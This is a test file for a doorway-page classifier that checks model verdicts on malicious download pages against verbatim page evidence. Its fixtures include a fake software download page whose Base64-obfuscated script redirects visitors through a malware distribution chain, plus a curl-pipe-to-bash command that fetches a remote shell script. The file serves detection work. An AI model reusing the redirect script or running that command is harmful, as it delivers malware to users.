import { describe, expect, test } from "bun:test";

import { navigationHop } from "../../website/test_helpers";
import { buildDoorwayClassificationInput, validateDoorwayClassification } from "./doorway_classify";

const MACFILEMEGAZ_HTML = `<!doctype html>
<html>
<head><title>Premium Download Hub - FileHub</title></head>
<body>
  <h1>Download For Any Platform</h1>
  <p>Fast, secure and verified software downloads optimized for every device. No Malware. Free Download.</p>
  <button class="dl-btn" onclick="goNow()">Download for Windows</button>
  <script>
    var _a = "aHR0cHM6Ly9nZXRtYWNhcHBzLm9yZy8/";
    var _b = "aD1lNDBjMmFmYzdhYzU1OGE1NTY5NjA2NjU1ZmE4MWE2NCZ6PTE4Mg==";
    function goNow() {
      var link = atob(_a) + atob(_b);
      var w = window.open('', '_blank');
      w.location.href = link;
    }
  </script>
</body>
</html>`;

describe("doorway classification", () => {
	test("validates a dedicated doorway when quote or redirect snippet is corroborated verbatim", () => {
		const verdict = validateDoorwayClassification({
			finding: "dedicated_doorway",
			reason: "Fake FileHub download page with Base64-obfuscated redirect to malware TDS.",
			evidenceQuote: "Fast, secure and verified software downloads optimized for every device",
			redirectSnippet: `var _a = "aHR0cHM6Ly9nZXRtYWNhcHBzLm9yZy8/";`,
		}, { html: MACFILEMEGAZ_HTML, url: "https://macfilemegaz.com/" });

		expect(verdict).toEqual({
			finding: "dedicated_doorway",
			reason: "Fake FileHub download page with Base64-obfuscated redirect to malware TDS.",
			evidenceQuote: "Fast, secure and verified software downloads optimized for every device",
			redirectSnippet: `var _a = "aHR0cHM6Ly9nZXRtYWNhcHBzLm9yZy8/";`,
		});
	});

	test("downgrades uncorroborated doorway claims to insufficient_evidence", () => {
		const verdict = validateDoorwayClassification({
			finding: "dedicated_doorway",
			reason: "Hallucinated claim",
			evidenceQuote: "Click here for your free prize winner",
			redirectSnippet: "window.location = 'https://not-on-page.example/'",
		}, { html: MACFILEMEGAZ_HTML, url: "https://macfilemegaz.com/" });

		expect(verdict).toEqual({
			finding: "insufficient_evidence",
			reason: "doorway claim was not corroborated by verbatim text or script on the page",
		});
	});

	test("preserves not_doorway verdicts and rejects malformed responses", () => {
		expect(validateDoorwayClassification({
			finding: "not_doorway",
			reason: "Independent software blog with an unrelated outbound link.",
			evidenceQuote: "",
			redirectSnippet: "",
		}, { html: MACFILEMEGAZ_HTML, url: "https://blog.example/" })).toEqual({
			finding: "not_doorway",
			reason: "Independent software blog with an unrelated outbound link.",
		});

		expect(() => validateDoorwayClassification({ finding: "bogus" }, { html: MACFILEMEGAZ_HTML, url: "https://macfilemegaz.com/" })).toThrow("invalid finding");
	});

	test("builds prompt input containing registration, full chain, and extracted redirect mechanism", () => {
		const hops = [
			navigationHop(0, "https://macfilemegaz.com/", { redirectTo: "https://getmacapps.org/?z=182", visitorStep: { submitted: [] } }),
			navigationHop(1, "https://getmacapps.org/?z=182", { redirectTo: "https://macstorehub.download/?m=182" }),
			navigationHop(2, "https://macstorehub.download/?m=182", { redirectTo: "https://macorax.com/" }),
			navigationHop(3, "https://macorax.com/", { contentCaptured: true }),
		];
		const input = buildDoorwayClassificationInput({
			url: "https://macfilemegaz.com/",
			redirectTo: "https://getmacapps.org/?z=182",
			status: 200,
			html: MACFILEMEGAZ_HTML,
			hops,
			destinationUrl: "https://macorax.com/",
			destinationFinding: { finding: "malware" },
			destinationEvidenceQuote: "curl -s 'https://5ztzs.angelinnhotels.com/ConvertImagesToWebP.sh' | bash",
			registration: { domain: "macfilemegaz.com", registrar: "Cloudflare, Inc.", registered: "2026-06-12", brandProtectionRegistrar: false },
		});
		const userContent = input[1]!.content;
		const userText = typeof userContent === "string" ? userContent : userContent[0]!.text;
		expect(userText).toContain("registrar=Cloudflare, Inc.");
		expect(userText).toContain("https://macfilemegaz.com/");
		expect(userText).toContain("https://macorax.com/");
		expect(userText).toContain("function goNow()");
		expect(userText).toContain("5ztzs.angelinnhotels.com/ConvertImagesToWebP.sh");
	});
});
